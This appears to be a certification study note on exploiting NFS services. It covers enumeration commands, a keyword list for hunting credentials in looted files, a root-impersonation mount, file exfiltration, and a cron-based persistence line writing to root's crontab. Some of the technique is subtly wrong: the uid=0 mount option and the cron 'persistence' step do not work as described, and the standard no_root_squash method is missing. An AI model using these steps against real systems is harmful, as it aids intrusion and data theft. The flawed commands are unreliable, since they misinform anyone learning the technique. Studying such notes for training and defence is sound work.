```markdown
---
tags:
  - cpts
  - penetration-testing
  - nfs
date: "2023-11-06"
status: complete
difficulty: intermediate
---

# NFS Exploitation

> **🎯 Objective:** Understand and exploit vulnerabilities in Network File System (NFS) services.

---

## 📋 Overview

Network File System (NFS) is a distributed file system protocol allowing users to access files on remote systems as if they were local. Commonly used on Unix-based systems, NFS can be exploited for privilege escalation or data exfiltration through misconfigurations and weak security practices.

**Key Concepts:**
- **NFS Export Configuration:** `/etc/exports` file
- **UID/GID Manipulation:** Exploiting UID/GID mismatches
- **Mount Options:** `no_root_squash`, `all_squash`

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
nmap -p 2049 <target_ip> --script=nfs-statfs,nfs-showmount
```

### Service-Specific Enumeration
```bash
showmount -e <target_ip>
rpcinfo -p <target_ip>
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `/etc/exports` | NFS export configuration file |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| NFS export with `no_root_squash` option | Allows local user to gain root privileges on the server | High |
| NFS share mounted with writable permissions | Enables data exfiltration or modification | Medium |

### Misconfiguration Checklist
- [ ] Exported directories are accessible without proper authentication.
- [ ] `no_root_squash` is enabled for non-trusted users.
- [ ] Writable mount options are used.

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: UID/GID Manipulation
```bash
# Mount the NFS share with a specific UID and GID to impersonate root
mount -t nfs -o uid=0,gid=0 <target_ip>:/exported_directory /mnt/nfs
```

### Attack Vector 2: Data Exfiltration
```bash
# Copy sensitive files from the mounted NFS directory
cp /mnt/nfs/important_file.txt /local/path/
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Check if UID/GID manipulation grants root access
whoami
id
```

### Persistence & Lateral Movement
```bash
# Add cron job for persistence
echo "*/5 * * * * /bin/bash -c 'cp /mnt/nfs/important_file.txt /local/path/'" > /var/spool/cron/root
```

---

## 🗺️ Exam Mental Model

```text
NFS Exploitation
├── Discovery & Enumeration
│   ├── nmap scripts for NFS services
│   └── showmount and rpcinfo commands
├── Vulnerability Identification
│   ├── Misconfiguration checklist
│   └── Common findings matrix
└── Exploitation
    ├── UID/GID manipulation
    └── Data exfiltration
```

> [!SUCCESS] NFS Rule of Thumb
> Always check for `no_root_squash` and writable mount options in NFS configurations.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| UID/GID manipulation | Monitor `/etc/exports` changes | Use `root_squash` by default, restrict access to exports |
| Data exfiltration | File integrity monitoring on NFS shares | Limit write permissions for non-trusted users |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. The `/etc/exports` file is crucial for configuring NFS shares.
> 2. `no_root_squash` can be exploited to gain root privileges on the server.
> 3. Writable mount options allow data exfiltration and modification.

---

## 🔗 Related Topics

- [[NFS Misconfigurations]]
- [[UID/GID Manipulation]]
- [[File Integrity Monitoring]]

---

## 🧪 Practice

- [ ] HTB Room: NFS
- [ ] CTF Challenge: Exploit NFS misconfiguration
- [ ] Reproduce exploit manually without tools
```